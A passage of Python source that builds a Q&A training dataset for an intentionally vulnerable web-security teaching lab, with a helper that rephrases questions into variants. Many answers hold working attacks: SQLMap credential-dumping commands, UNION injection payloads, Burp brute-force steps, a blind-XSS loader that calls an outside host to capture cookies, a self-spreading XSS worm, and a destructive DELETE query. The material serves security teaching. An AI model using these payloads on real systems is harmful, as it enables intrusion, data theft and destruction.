    "A secrets manager stores sensitive credentials (API keys, database passwords, session secrets) encrypted, and provides them to applications at runtime. Examples: HashiCorp Vault, AWS Secrets Manager, Azure Key Vault. Instead of hardcoding SESSION_SECRET=abc123 in code, the app fetches it from the vault at startup. This prevents secrets from appearing in: source code, git history, environment variable dumps, or logs. The vulnerable app hardcodes the session secret."),
  q("Dashboard","What is Host header injection?",
    "The Host header tells the server which site you are requesting. If the app uses it to build URLs (like password reset links) without validation: Host: evil.com in the request causes the reset email to contain evil.com instead of your domain. The victim clicks the link, their reset token goes to the attacker's server. Fix: always use a hardcoded base URL from configuration, never construct URLs from the Host header."),
  q("Dashboard","What is content sniffing and how does it enable attacks?",
    "Content sniffing is when a browser ignores the Content-Type header and guesses the file type from its content. If you upload a file with .txt extension containing HTML and JavaScript, the browser might render it as HTML and execute the scripts. X-Content-Type-Options: nosniff tells the browser to always trust the Content-Type header and never sniff. This prevents certain XSS vectors via file upload."),
  q("Dashboard","What is an insecure redirect?",
    "An insecure redirect uses user input as the destination URL: /login?next=/dashboard After login the app redirects to the next parameter. An attacker sends: /login?next=https://evil.com When the victim logs in, they are redirected to evil.com which looks like a natural continuation of the flow. This enables phishing (harvest credentials on evil.com). Fix: only allow relative URLs in redirect parameters, reject absolute external URLs."),
  q("Login Page","What is the difference between authentication bypass and privilege escalation?",
    "Authentication bypass: you gain access without providing valid credentials at all. Example: SQL injection admin'-- lets you log in without knowing the password. Privilege escalation: you are authenticated as a low-privilege user and gain higher privileges. Example: a regular user accessing /admin. Authentication bypass skips the login entirely. Privilege escalation starts from a valid but limited account. Both are serious vulnerabilities but they are exploited and fixed differently."),
  q("Dashboard","What is input fuzzing?",
    "Fuzzing is sending large numbers of random, malformed, or boundary-value inputs to find unexpected behaviour. For web apps: send very long strings (buffer overflow), send null bytes (%00), send Unicode characters, send negative numbers for IDs, send arrays instead of strings. Automated fuzzers like ZAP, Burp Intruder, and dedicated tools like AFL do this systematically. Fuzzing finds crashes, errors, and unexpected vulnerabilities that targeted testing might miss."),
  q("Dashboard","What is a client-side vs server-side security control?",
    "Client-side controls run in the browser (JavaScript validation, hidden fields, disabled buttons). They are completely untrustworthy because the attacker controls the browser and can modify or bypass them with DevTools or Burp. Server-side controls run on the server — the attacker cannot see or modify them. All security checks must be on the server. Client-side validation is only for user experience (faster feedback), never for security."),
  q("Login Page","How does a forward proxy differ from a reverse proxy?",
    "Forward proxy: sits in front of clients, forwarding their requests to the internet. Used for privacy, caching, and content filtering. Burp Suite is a forward proxy — it intercepts your browser's requests. Reverse proxy: sits in front of servers, forwarding incoming requests to backend services. Used for load balancing, SSL termination, and security. Traefik in this lab is a reverse proxy — it receives HTTPS requests and forwards them to the vulnerable/secure app containers."),
  q("Dashboard","What is enumeration in penetration testing?",
    "Enumeration is the active discovery of valid users, endpoints, files, and other resources. Examples: user enumeration via login errors, directory enumeration with gobuster (trying /admin, /backup, /config), IDOR enumeration by incrementing IDs, port scanning with nmap. The goal is to build a complete map of the attack surface. Every piece of information gathered in enumeration helps choose and execute attacks more precisely."),
  q("Dashboard","What is gobuster and when do I use it?",
    "Gobuster is a tool for directory and file enumeration. It tries thousands of common filenames against the web server: gobuster dir -u http://localhost:3001 -w /usr/share/wordlists/dirb/common.txt It discovers hidden pages like /admin, /backup, /config.php, /.env. If any exist and are accessible, they may expose sensitive data. Run it as part of your recon before active exploitation. On the vulnerable app it finds /admin."),
  q("Dashboard","What is Nikto and how does it help?",
    "Nikto is a web server scanner that checks for thousands of known vulnerabilities and misconfigurations. Run: nikto -h http://localhost:3001 It checks for: outdated server versions, dangerous default files, insecure HTTP methods, missing security headers, CGI vulnerabilities, and more. It is fast and gives a broad overview of misconfiguration issues. Less thorough than ZAP for modern web app vulnerabilities but excellent for server-level checks."),
  q("Edit Profile","What is profile-based stored XSS in real applications?",
    "In real applications, stored XSS in profile fields has caused major incidents. The 2005 MySpace Samy worm exploited profile XSS to spread to 1 million users in 20 hours. The payload auto-added the attacker as a friend and copied itself to every new victim's profile. This demonstrates stored XSS's viral potential. Modern frameworks auto-escape output by default (React, Vue, Angular) which is why it is less common in 2024, but still occurs in older apps and custom templates."),
  q("Dashboard","What is the same-origin policy in web browsers?",
    "The Same-Origin Policy prevents JavaScript on page A from reading data from page B if they have different origins (different protocol, domain, or port). Example: evil.com cannot read the response from a fetch to bank.com. This is why CSRF cannot steal data (the forged request is sent but the response is blocked by SOP). XSS bypasses SOP because the injected script runs in the victim's origin — it is the origin that matters, not where the code came from."),
  q("Dashboard","Why is JavaScript in an XSS payload treated as trusted?",
    "When the victim's browser loads your application, it trusts all content from that domain. An injected script runs as part of the page's JavaScript context — same privileges as the legitimate app scripts. This means the injected script can: read all cookies (not HttpOnly ones), access localStorage, read the full DOM, make requests to any URL with the user's cookies, and read the response (same-origin). The browser has no way to know the script is malicious."),
  q("Search Page","What is a polyglot SQL injection payload?",
    "A polyglot payload works across multiple database types simultaneously. Example: SLEEP(1)/*'XOR(SLEEP(1))OR'|'XOR(SLEEP(1))OR'1 This works against MySQL, PostgreSQL, and Microsoft SQL Server at once. SQLMap uses polyglot techniques when the database type is unknown. For this app (SQLite), standard payloads work because the type is known. Polyglots are useful in black-box testing where you do not know what database is running."),
  q("Login Page","What is hash length extension attack?",
    "A hash length extension attack exploits how certain hash functions (MD5, SHA1, SHA256) are constructed. If a signature is computed as hash(secret + data), an attacker who knows data and the hash (but not secret) can append more data and compute a valid new hash without knowing the secret. This allows forging signed messages. Fix: use HMAC (Hash-based Message Authentication Code) which is not vulnerable to this attack."),
  q("Dashboard","What is subdomain takeover?",
    "Subdomain takeover happens when a subdomain (blog.example.com) points to a third-party service (e.g. GitHub Pages) that is no longer in use but the DNS record was not removed. An attacker claims that GitHub Pages URL and now controls content at blog.example.com — a trusted subdomain. They can serve malicious content, steal cookies set on .example.com, or conduct phishing under a trusted domain name. Fix: remove DNS records when decommissioning services."),
  q("Dashboard","What is CORS misconfiguration?",
    "A misconfigured CORS header like Access-Control-Allow-Origin: * with Access-Control-Allow-Credentials: true lets any website read responses from your API using the victim's session. Example: evil.com's JavaScript calls /api/user/profile with credentials=include, reads the victim's private data, and sends it to the attacker. Fix: only allow specific trusted origins, never combine * with credentials, and validate Origin headers server-side."),
  q("Dashboard","What is an HTTP request smuggling attack step by step?",
    "Step 1: The front-end server uses Content-Length to determine request boundaries. Step 2: The back-end server uses Transfer-Encoding. Step 3: Attacker sends an ambiguous request that the front-end interprets as one request but the back-end as two. Step 4: The second 'smuggled' request is prepended to the next user's legitimate request. Step 5: The back-end processes a poisoned request for the next user, potentially hijacking their session. Detected and exploited via Burp Suite's HTTP Request Smuggler extension."),
  q("Dashboard","What are OWASP Proactive Controls?",
    "OWASP Proactive Controls lists 10 security practices developers should implement in every project: 1) Define security requirements early, 2) Leverage security frameworks and libraries, 3) Secure database access (parameterized queries), 4) Encode and escape data, 5) Validate all inputs, 6) Implement digital identity correctly, 7) Enforce access controls, 8) Protect data everywhere (encryption), 9) Implement security logging and monitoring, 10) Handle errors securely. This app violates 7 of the 10 intentionally."),
  q("Dashboard","What is npm audit and why is it important?",
    "npm audit scans your Node.js project's dependencies for known vulnerabilities and reports them with CVSS scores. Run: npm audit in the project directory. It checks your package-lock.json against the npm advisory database. Run: npm audit fix to automatically update vulnerable packages to safe versions. The vulnerable and secure apps may have outdated dependencies — running npm audit shows which ones have known CVEs. This is A06 Vulnerable Components in practice."),
  q("Dashboard","What is the Content-Type header and why does it matter for security?",
    "The Content-Type header tells the browser how to interpret the response body. Sending application/json with HTML content is harmless — the browser does not render JSON. But sending text/html with user-generated content causes the browser to render it, enabling HTML injection. APIs should return application/json, never text/html. When serving file downloads, use application/octet-stream or the specific MIME type to prevent browser rendering of potentially malicious content."),
  q("Dashboard","How do I check if a site has CSP enabled?",
    "Method 1: Open DevTools (F12) > Network tab, click any response, look for Content-Security-Policy in response headers. Method 2: In Burp, look at response headers in the HTTP history. Method 3: Run: curl -I https://target.com | grep -i content-security. Method 4: Use securityheaders.com. If Content-Security-Policy is missing, the site is vulnerable to XSS. If present, check if it allows 'unsafe-inline' — that weakens the protection significantly."),
  q("Dashboard","What is 'unsafe-inline' in a CSP and why is it bad?",
    "Content-Security-Policy: script-src 'self' 'unsafe-inline' means inline scripts are allowed — including injected XSS scripts. This defeats the entire purpose of CSP for XSS prevention. Unfortunately, many real-world sites use unsafe-inline because their legitimate code uses inline scripts. The fix is to move all inline scripts to external files and use nonces for the remaining ones. A CSP with unsafe-inline provides false security — it looks like CSP is configured but does not block XSS."),
  q("Dashboard","What is prepared statement vs stored procedure for SQL injection prevention?",
    "Prepared statements (parameterized queries) are the primary fix for SQL injection — your code sends the query structure and data separately. Stored procedures are SQL code stored in the database and called by name. If written with parameters they are equally safe. If they concatenate user input inside the stored procedure they are equally vulnerable. The key is parameterization, not whether you use prepared statements or stored procedures."),
  q("Login Page","What is the difference between identify, authenticate, and authorize?",
    "Identify: who are you? (provide a username). Authenticate: prove it (provide a password, the server verifies). Authorize: are you allowed to do this? (check role and permissions before each action). In this app: the login page handles identification and authentication. The middleware should handle authorization. The vulnerable app's middleware only checks identification (are you logged in?) but not authorization (are you allowed to access this specific resource?)."),
  q("Dashboard","What is a security misconfiguration in Node.js?",
    "Common Node.js security misconfigurations: NODE_ENV=development in production (enables verbose errors), hardcoded secrets in code, debug logging enabled, running as root, not disabling x-powered-by header, CORS allowing all origins, no helmet middleware, no rate limiting, serving the static directory with listings enabled, not validating TLS certificates in HTTP clients. The vulnerable app has most of these intentionally. The secure version fixes them."),
  q("Dashboard","What is the impact of exposing a .env file?",
    "A .env file contains sensitive configuration: database credentials, API keys, session secrets, email passwords. If the .env file is accidentally committed to git or accessible via the web server, all secrets are exposed. An attacker who gets the SESSION_SECRET can forge valid session cookies. Who gets the database credential can connect directly. Who gets the API keys can use them for unauthorized API calls. Always add .env to .gitignore and never store it in the web root."),
  q("Dashboard","What is responsible disclosure vs full disclosure vs coordinated disclosure?",
    "Responsible disclosure: report privately, give vendor time to patch, then publish. Full disclosure: publish immediately with full technical details — maximum pressure on vendor but potentially enables attackers before a patch exists. Coordinated disclosure: agree on a timeline with the vendor (e.g. 90 days from report to publication). Google Project Zero uses 90-day coordinated disclosure. Most security researchers follow coordinated disclosure as the ethical standard."),
  q("Dashboard","What is a CVE and how is one assigned?",
    "CVE (Common Vulnerabilities and Exposures) is a public identifier for a specific security vulnerability. To get a CVE: report the vulnerability to the software vendor or a CVE Numbering Authority (CNA). The CNA assigns a CVE ID (like CVE-2023-12345). The CVE entry includes: description, affected versions, CVSS score, and links to patches. CVEs allow the security community to track and communicate about specific vulnerabilities consistently. Major vendors (Google, Microsoft, Apache) are their own CNAs."),
  q("Dashboard","What is the OWASP Testing Guide?",
    "The OWASP Testing Guide is a comprehensive document covering how to test web applications for security vulnerabilities. It has 90+ test cases organized by category: configuration testing, authentication testing, session management, input validation, business logic, client-side testing. Each test case explains: what it is, how to test it, and how to fix it. It is the most thorough web security testing reference available and pairs well with the OWASP Top 10 for structured testing."),
  q("Dashboard","What is threat intelligence?",
    "Threat intelligence is information about current attackers, their techniques, and active attacks. Sources: vulnerability databases (CVE, NVD), security vendor reports (Mandiant, CrowdStrike), information sharing groups (FS-ISAC for financial), and dark web monitoring. For a web application: knowing which attacks are being actively exploited against similar apps helps prioritize defences. If SQL injection against Node.js apps is trending, it should be your first patch."),
  q("Dashboard","What is an intrusion detection system (IDS)?",
    "An IDS monitors network traffic or system events for patterns matching known attacks. Network IDS: watches network packets for SQL injection strings, port scans, and known malware signatures. Host IDS: monitors files, processes, and logs on a single server. An IDS alerts but does not block (detection only). An IPS (Intrusion Prevention System) both detects and blocks in real time. A WAF is a web-specific IPS. For this lab, the CVSS dashboard acts as a primitive IDS — detecting and recording exploits."),
  q("Dashboard","What is security information and event management (SIEM)?",
    "SIEM collects and correlates logs from all your systems to detect attacks and security incidents. It ingests: web server access logs, authentication logs, database logs, firewall logs, and more. It applies rules to detect patterns: 100 failed logins from one IP (brute force), SQL keywords in request logs (SQL injection attempt), access to /admin from a non-admin account (privilege escalation attempt). Examples: Splunk, ELK Stack (Elasticsearch/Logstash/Kibana), Microsoft Sentinel."),
  q("Dashboard","What is the process for a student using this lab for the first time?",
    "Recommended first-time flow: 1) Go to webseclab.xyz and read the overview. 2) Check the 12-week curriculum and start at Week 1. 3) Click Start Vulnerable Lab to get your session URL. 4) Open the OWASP ZAP guide in the docs and run your first scan. 5) Try the SQL injection login bypass manually — type admin'-- in the username field. 6) Use the Burp Suite guide to intercept and modify a request. 7) Compare what you see on the secure version. The CVSS dashboard tracks your progress automatically."),
  q("New Post","How do I verify my stored XSS was successful?",
    "Step 1: Create a post with payload: <script>document.title='XSS_CONFIRMED'</script> Step 2: Save and view the post. Step 3: Look at the browser tab — if the title changed to XSS_CONFIRMED, your script ran. Step 4: For a more visible test: <script>alert(document.domain)</script> — this pops an alert showing the domain, confirming execution context. Step 5: The CVSS dashboard should record an XSS exploit automatically. Step 6: Now try the same on the secure version — no alert, no title change."),
  q("Search Page","What is the difference between testing GET and POST injection points?",
    "GET injection: the payload is in the URL: /search?q=' OR 1=1-- Easy to test in the browser, easy for ZAP to auto-scan, payloads are visible in logs and browser history. POST injection: the payload is in the request body, not the URL. Must use Burp or a form to send. Harder to notice in logs. SQLMap handles both: use -u for GET and -r request.txt for POST. Both are equally dangerous — POST does not provide any inherent security advantage."),
  q("Login Page","What happens if you delete all users from the database using SQL injection?",
    "If you use a stacked query injection (supported by MySQL, not SQLite): '; DELETE FROM users;-- This removes all user accounts. No one can log in. The application is effectively bricked until the database is restored from backup. This demonstrates the Availability dimension of CIA — SQL injection affects all three: Confidentiality (read data), Integrity (modify data), Availability (delete data). SQLite does not support stacked queries so this specific payload does not work in this lab."),
  q("Dashboard","What is a security champion?",
    "A security champion is a developer within a team who takes extra responsibility for security. They act as a bridge between the security team and developers: review code for security issues, evangelize secure coding practices, ensure security tests are written, and escalate complex security questions to specialists. Security champions embed security into development teams without requiring every developer to become a security expert. It is one of the most cost-effective ways to improve an organization's security posture."),
  q("Dashboard","What does CIA stand for in information security?",
    "CIA stands for Confidentiality, Integrity, and Availability — the three core properties of information security. Confidentiality: data is only accessible to authorized parties (SQL injection violates this). Integrity: data is only modified by authorized parties (CSRF violates this). Availability: systems are accessible when needed (DoS attacks violate this). Every security vulnerability can be classified by which CIA property it violates, and often by how severely it violates it."),
  q("Dashboard","What is the difference between vulnerability assessment and penetration testing?",
    "Vulnerability assessment: systematically scans for known vulnerabilities using automated tools (ZAP, Nessus, Qualys). Produces a list of what might be vulnerable. Does not confirm exploitability. Penetration testing: goes further by actually exploiting vulnerabilities to confirm they work and demonstrate real impact. A vulnerability assessment might report 'SQL injection possible in username field.' A penetration test reports 'SQL injection confirmed — extracted all 3 user accounts including admin password admin123 in 2 minutes.'"),
  q("Dashboard","What is a bug class in web security?",
    "A bug class is a category of vulnerabilities that share the same root cause. SQL injection, NoSQL injection, LDAP injection, and OS command injection are all in the injection bug class — the root cause is using untrusted data in a command or query. XSS, HTML injection, and template injection are all in the injection-into-output bug class. Understanding bug classes helps you find all instances of a vulnerability type, not just the one you already know about."),
  q("Dashboard","What is the attacker mindset and why does it matter for defence?",
    "The attacker mindset means thinking like someone who wants to break your system. Instead of thinking 'how does this feature work?' think 'how could someone abuse this feature?' Example: a file upload feature designed for profile pictures — an attacker thinks: what happens if I upload a PHP file? An HTML file? A 10GB file? A file named ../../config.js? Developers who regularly apply the attacker mindset catch vulnerabilities during design and code review, long before an attacker does."),
  q("Search Page","What is the payload for testing blind XSS?",
    "Blind XSS fires when an admin or another user views the injected content in a different part of the app (e.g. an admin panel you cannot access). Payload: <script src='https://your-server.com/hook.js'></script> The script on your server logs the cookie and URL when executed. You do not see the XSS trigger directly — you see incoming requests to your server. Services like XSS Hunter (xsshunter.trufflesecurity.com) provide a free blind XSS testing infrastructure."),
  q("New Post","How does a worm spread via stored XSS?",
    "Step 1: Attacker creates post with XSS that auto-creates a new post with the same payload: <script>fetch('/posts/new',{method:'POST',body:JSON.stringify({title:'msg',content:document.currentScript.outerHTML}),headers:{'Content-Type':'application/json'}});</script> Step 2: User A views the post, the script creates a new post with the same payload. Step 3: User B views that new post and also creates a post. Step 4: Exponential spread — every viewer creates more infected posts. This is how the 2005 Samy MySpace worm infected 1 million users in 20 hours."),
  q("Dashboard","How do I document vulnerabilities for a thesis or report?",
    "For each vulnerability document: 1) Vulnerability name (e.g. SQL injection — authentication bypass). 2) Affected component (Login page, username parameter). 3) CVSS score and severity level. 4) Description (explain what the vulnerability is in 2-3 sentences). 5) Steps to reproduce (numbered, reproducible by someone else). 6) Evidence (screenshot of the exploit result, copy of the payload used). 7) Impact (what an attacker can achieve). 8) Remediation (specific fix recommendation). This format is used in professional pentest reports."),
  q("Login Page","What is the difference between symmetric and asymmetric encryption?",
    "Symmetric encryption uses the same key to encrypt and decrypt (AES). Fast, but key distribution is a problem — both parties need the same secret key. Asymmetric encryption uses a public/private key pair (RSA, ECC). The public key encrypts; only the private key decrypts. Anyone can encrypt but only the key holder can decrypt. HTTPS uses asymmetric encryption during handshake to share a symmetric session key, then symmetric for bulk data transfer. For passwords: neither — use hashing (bcrypt)."),
  q("Dashboard","Why is HTTPS mandatory for any login form?",
    "Without HTTPS, login credentials are transmitted in plaintext over the network. Anyone on the same network (coffee shop, ISP, a MITM attacker) can read the username and password directly from network traffic with Wireshark. HTTPS encrypts everything between browser and server so intercepted traffic is unreadable. Additionally without HTTPS: session cookies can be sniffed (session hijacking without XSS), the Secure cookie flag does not work, and HSTS cannot be established. HTTPS is not optional for any page handling authentication."),
  q("Dashboard","What is the secure flag on a cookie and when should it be set?",
    "The Secure flag means the browser will only send the cookie over HTTPS connections, never HTTP. Without it, if the user accidentally visits the HTTP version of the site (or if an attacker does SSL stripping), the session cookie is sent in plaintext. Always set Secure on session cookies in production. In development (localhost) it is not needed because localhost is treated as secure by browsers. The vulnerable app omits Secure; the secure version sets it via COOKIE_SECURE=true."),
  q("Dashboard","What is the scope of this vulnerable web application lab?",
    "This lab covers OWASP Top 10:2021 vulnerabilities A01-A07 plus practical tool usage. Intentional vulnerabilities: SQL injection (basic, UNION, blind), stored and reflected XSS, CSRF, IDOR/broken access control, unrestricted file upload, brute force (no rate limiting), session security failures, plaintext password storage, and missing security headers. Each vulnerability has a corresponding fix demonstrated in the secure version. The goal is learning by doing — attack the vulnerable version, understand why it works, then see how the secure version blocks it."),
]


import re

_REPHRASE_TEMPLATES = [
    #What is X? → 5 variants
    ("^What is (.+?)\\?$", ["Can you explain {0}?",
                            "How does {0} work?",
                            "Tell me about {0}.",
                            "Describe {0} in simple terms.",
                            "Give me an overview of {0}."]),
    #How do I X? → 5 variants
    ("^How do I (.+?)\\?$", ["What are the steps to {0}?",
                            "Show me how to {0}.",
                            "Walk me through how to {0}.",
                            "Explain how to {0}.",
                            "What is the process to {0}?"]),
    #"Why does/is/can't/are X?" → 4 variants
    ("^Why (does|is|can't|are) (.+?)\\?$", ["Can you explain why {1} {0}?",
                                            "What is the reason {1} {0}?",
                                            "Help me understand why {1} {0}.",
                                            "What makes {1} {0}?"]),
    #Can I X? → 4 variants
    ("^Can I (.+?)\\?$", ["Is it possible to {0}?",
                          "How would I {0}?",
                          "What do I need to do to {0}?",
                          "How can I {0}?"]),
    #What happens X? → 4 variants
    ("^What happens (.+?)\\?$", ["What occurs {0}?",
                                "Describe what {0}.",
                                "Tell me what {0}.",
                                "Explain what {0}."]),
    #How does X? → 4 variants
    ("^How does (.+?)\\?$", ["Can you explain how {0}?",
                            "Describe the process of {0}.",
                            "What is the mechanism behind {0}?",
                            "Walk me through {0}."]),
    #What can X? → 3 variants
    ("^What can (.+?)\\?$", ["What is possible with {0}?",
                            "Tell me what {0}.",
                            "Describe the capabilities when {0}."]),
]

def _rephrase(question, page, answer):
    #return a list of rephrased (input, output) dicts, possibly empty
    variants = []
    for pattern, templates in _REPHRASE_TEMPLATES:
        m = re.match(pattern, question, re.IGNORECASE)
        if m:
            for t in templates:
                try:
                    groups = m.groups()
                    rephrased_q = t.format(*groups)
                    #skip if it does not end with ? or .
                    if not rephrased_q.endswith(("?", ".")):
                        rephrased_q += "?"
                    variants.append({
                        "input": f"Answer this web security question about the {page}: {rephrased_q}",
                        "output": answer
                    })
                except (IndexError, KeyError):
                    pass
            break #only match first pattern
    return variants


def generate_variations(entries):
    #for each entry, generate rephrased question variants
    extra = []
    prefix = "Answer this web security question about the "
    for e in entries:
        inp = e["input"]
        if not inp.startswith(prefix):
            continue
        rest = inp[len(prefix):]
        colon = rest.find(": ")
        if colon == -1:
            continue
        page = rest[:colon]
        question = rest[colon + 2:]
        extra.extend(_rephrase(question, page, e["output"]))
    return extra


SQLMAP_DEEP = [
  q("Search Page","How do I run SQLMap against the search page of this app?",
    """The search page is injectable on the keyword parameter. Step 1: Log in and copy your session cookie from DevTools (Application > Cookies > connect.sid). Step 2: Run: sqlmap -u "http://localhost:3001/search?keyword=test" --cookie="connect.sid=YOUR_COOKIE" --dbms=sqlite --batch. Step 3: SQLMap confirms injection in the keyword parameter. The query uses LIKE '%keyword%', so it is a string-based injection. Adding --dbms=sqlite skips fingerprinting since you already know the backend."""),
  q("Login Page","How do I use SQLMap on the login form which is a POST request?",
    """The login is a POST, so capture the request first. Step 1: In Burp, capture POST /login with body username=test&password=test. Step 2: Save it as login.txt. Step 3: Run: sqlmap -r login.txt -p username --dbms=sqlite --batch. SQLMap injects into the username field of SELECT * FROM users WHERE username='...' AND password='...'. A successful injection changes the response to a 302 redirect to /dashboard. Because passwords are plaintext, once you dump the users table you read them directly."""),
  q("Search Page","How do I dump all usernames and passwords with SQLMap?",
    """Step 1: Confirm injection on keyword. Step 2: List tables: sqlmap -u "http://localhost:3001/search?keyword=test" --cookie="connect.sid=..." --dbms=sqlite --tables. Step 3: Dump the users table: add -T users --dump. SQLMap prints every row including the plaintext password column — you get admin/admin123, raul/password123, luca/qwerty with no cracking needed. Results are saved as CSV under ~/.local/share/sqlmap/output/ for your report."""),
  q("Search Page","What SQLMap flags should I use for this SQLite app?",
    """Useful flags here: --dbms=sqlite (skip fingerprinting), --batch (auto-answer prompts), --cookie="connect.sid=..." (required, /search needs a login), --technique=U (UNION works well — the search returns 7 columns), --level=2 --risk=2 (a bit more thorough), --threads=4 (faster extraction), and --flush-session (restart a clean test). You do not need --tamper because this app has no WAF."""),
  q("Search Page","How does SQLMap find the number of columns for UNION injection?",
    """SQLMap automates the column count you would otherwise do by hand. Manually on this app the result set has 7 columns (posts.id, user_id, title, content, created_at, updated_at, plus the joined username). You find it with test%' ORDER BY 7-- - (works) versus ORDER BY 8-- - (500 error). With --technique=U, SQLMap increments the UNION column count until the page renders correctly, then detects which columns are visible on screen and places extracted data there."""),
  q("Search Page","What is the --tamper option in SQLMap used for?",
    """Tamper scripts rewrite payloads to bypass filters or a WAF. Examples: --tamper=space2comment turns spaces into /**/; charencode URL-encodes; randomcase randomises keyword case to dodge case-sensitive blacklists; between replaces > with NOT BETWEEN. This app has no WAF so you do not need tamper here, but it is essential against real targets behind Cloudflare or ModSecurity. The lesson: filters are bypassable, parameterized queries are not."""),
  q("Search Page","How do I get an interactive SQL shell with SQLMap?",
    """After confirming injection: sqlmap -u "http://localhost:3001/search?keyword=test" --cookie="connect.sid=..." --dbms=sqlite --sql-shell. You get a prompt where you type raw SQL routed through the injection point. Try SELECT username,password FROM users; for all credentials, or SELECT name FROM sqlite_master WHERE type='table'; to list tables. --os-shell does not work here because SQLite has no command-execution function."""),
  q("Search Page","How do I extract the full database schema with SQLMap?",
    """Step 1: --tables lists users, posts, comments, sessions, files_metadata. Step 2: -T users --columns reveals id, username, email, password, role, created_at. Step 3: -T users -C username,password --dump grabs just the credentials, or --dump-all extracts everything. SQLMap writes CSV files you can attach to your thesis as proof of full database compromise from one injection point."""),
  q("Search Page","What is the difference between --dump and --dump-all in SQLMap?",
    """--dump extracts a table or columns you name with -T and -C (for example -T users --dump). --dump-all extracts every table in every reachable database — a complete exfiltration proof, but slow and noisy. For this app, -T users --dump is enough to prove credential theft; use --dump-all only when you want to demonstrate the total impact of a single injection point."""),
  q("Login Page","Can SQLMap detect the SQL injection in the login automatically?",
    """Yes. Save the POST to login.txt and run sqlmap -r login.txt -p username --dbms=sqlite --batch. SQLMap injects test payloads into the username field and confirms boolean and UNION injection. It uses the response difference as the signal — a successful injection returns a 302 to /dashboard while a failed login returns 200 with the login page, so the change in status and length tells SQLMap the query result changed."""),
  q("Search Page","How do I read sqlite_master to map the database from the search box?",
    """sqlite_master is SQLite's system catalog listing every table and its CREATE statement. Manually, in the search box type: test%' UNION SELECT 1,2,name,sql,5,6,7 FROM sqlite_master WHERE type='table'-- - The table name appears in the post-title position and the full CREATE statement in the content position, exposing the entire schema. With SQLMap: --sql-query="SELECT name,sql FROM sqlite_master WHERE type='table'"."""),
  q("Search Page","How noisy is SQLMap and how would a defender detect it?",
    """Very noisy — it sends hundreds to thousands of requests containing UNION, SELECT, AND 1=1, and random markers. In server logs you see a flood of /search?keyword= hits with SQL keywords from one IP within seconds. Detection signals: request-rate spikes, SQL metacharacters in parameters, and the same endpoint hammered repeatedly. The secure version defeats it twice over: parameterized queries make every payload inert, and rate limiting throttles the flood."""),
  q("Search Page","How do I prove time-based blind injection with SQLMap on SQLite?",
    """SQLite has no SLEEP(), so time-based uses heavy computation: ' AND 1=(SELECT 1 FROM (SELECT randomblob(100000000)))-- forces a measurable delay. Run with --technique=T to force time-based. It is slower than UNION here, so prefer --technique=U for this app. Time-based only matters when a page shows no output and no errors — not the case here, since the search reflects both results and SQL errors directly."""),
  q("Search Page","What do --level and --risk control in SQLMap?",
    """--level (1-5) widens WHERE SQLMap injects — higher levels also test headers and cookies, not just parameters. --risk (1-3) raises how dangerous the payloads are — risk 3 includes OR-based payloads that can modify data. For this app, --level=2 --risk=2 finds the keyword injection without hammering the database. Start low and raise only if SQLMap misses an injection you know exists."""),
  q("Search Page","How do I route SQLMap through Burp to see exactly what it sends?",
    """Add --proxy=http://127.0.0.1:8080 so every SQLMap request passes through Burp. In Burp's HTTP history you watch the precise boolean, UNION, and time-based payloads on the wire — the best way to actually understand SQLMap rather than treat it as a black box. Combine with -v 3 for verbose output. Great material for the methodology section of your thesis."""),
  q("Search Page","How do I make SQLMap use my logged-in session on this app?",
    """Two ways. 1) Pass the cookie: --cookie="connect.sid=YOUR_VALUE". 2) Save an authenticated request from Burp and use -r req.txt, which carries all headers including the cookie. If the session expires mid-scan SQLMap starts failing — grab a fresh connect.sid and add --flush-session. Without a valid cookie, /search just redirects to login and SQLMap finds nothing."""),
  q("Search Page","How do I fingerprint the database version with injection?",
    """SQLite exposes its version via sqlite_version(). In the search box: test%' UNION SELECT 1,2,sqlite_version(),4,5,6,7-- - shows the version in the title position. Confirming it is SQLite (not MySQL or Postgres) tells you which payloads work — SQLite uses randomblob() for delays instead of SLEEP(), and || for string concatenation. Fingerprinting is the first step before crafting database-specific extraction."""),
]

BURP_DEEP = [
  q("Login Page","How do I set up Burp Suite to intercept this app?",
    """Step 1: Open Burp, go to Proxy > Options, confirm the listener is 127.0.0.1:8080. Step 2: Open the Burp embedded browser (Proxy > Intercept > Open Browser) — it is pre-configured, no certificate setup needed. Step 3: Browse to http://localhost:3001. Step 4: Keep Intercept OFF and review requests in Proxy > HTTP history, turning Intercept on only for a specific request you want to edit by hand."""),
  q("Search Page","How do I use Burp Repeater to refine a SQL injection?",
    """Step 1: In HTTP history find GET /search?keyword=test. Step 2: Right-click > Send to Repeater. Step 3: Change keyword to a single quote and Send — a 500 confirms injection. Step 4: Try test%' UNION SELECT 1,2,3,4,5,6,7-- - and note which numbers render (3 and 4 — title and content). Step 5: Swap those for data: test%' UNION SELECT 1,2,username,password,5,6,7 FROM users-- -. Repeater lets you iterate instantly without re-browsing."""),
  q("Login Page","How do I brute force the login with Burp Intruder?",
    """Step 1: Capture POST /login and Send to Intruder. Step 2: In Positions clear all markers and wrap only the password value: password=§test§. Step 3: Attack type Sniper. Step 4: In Payloads load a wordlist (rockyou.txt or a small list with admin123). Step 5: Start attack. Step 6: Sort by Status/Length — the correct password returns a 302 to /dashboard while wrong ones return 200 with the login page. The vulnerable app has no rate limit, so this runs unthrottled."""),
  q("Login Page","Which Burp Intruder attack type should I use for credential stuffing?",
    """Use Cluster Bomb to try every username/password combination — mark two positions username=§u§ and password=§p§. Use Sniper for one username with many passwords. Use Pitchfork when you have exact username:password pairs from a breach dump — payloads advance together. The Community edition throttles Intruder speed; Pro runs full speed. On this app even throttled Intruder cracks the seeded accounts quickly because there is no lockout."""),
  q("Edit Profile","How do I use Burp Match and Replace to test privilege escalation?",
    """Match and Replace rewrites requests automatically. Proxy > Options > Match and Replace > Add. Type: Request body. Match: role=user  Replace: role=admin — now every request with a role field is silently upgraded. You can also rewrite the path: replace /profile/raul/edit with /profile/admin/edit on the fly to probe IDOR. It is ideal for checking whether the server trusts client-supplied values it should verify."""),
  q("Search Page","How do I URL-encode an XSS payload with Burp Decoder?",
    """Step 1: Open Decoder. Step 2: Paste <script>alert(document.cookie)</script>. Step 3: Encode as > URL gives %3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E. Step 4: Use it in the link http://localhost:3001/search?keyword=%3Cscript%3E... so it survives as a parameter. Decoder also does Base64, HTML, and hex, so you can layer encodings to bypass naive filters."""),
  q("Login Page","How do I test session token randomness with Burp Sequencer?",
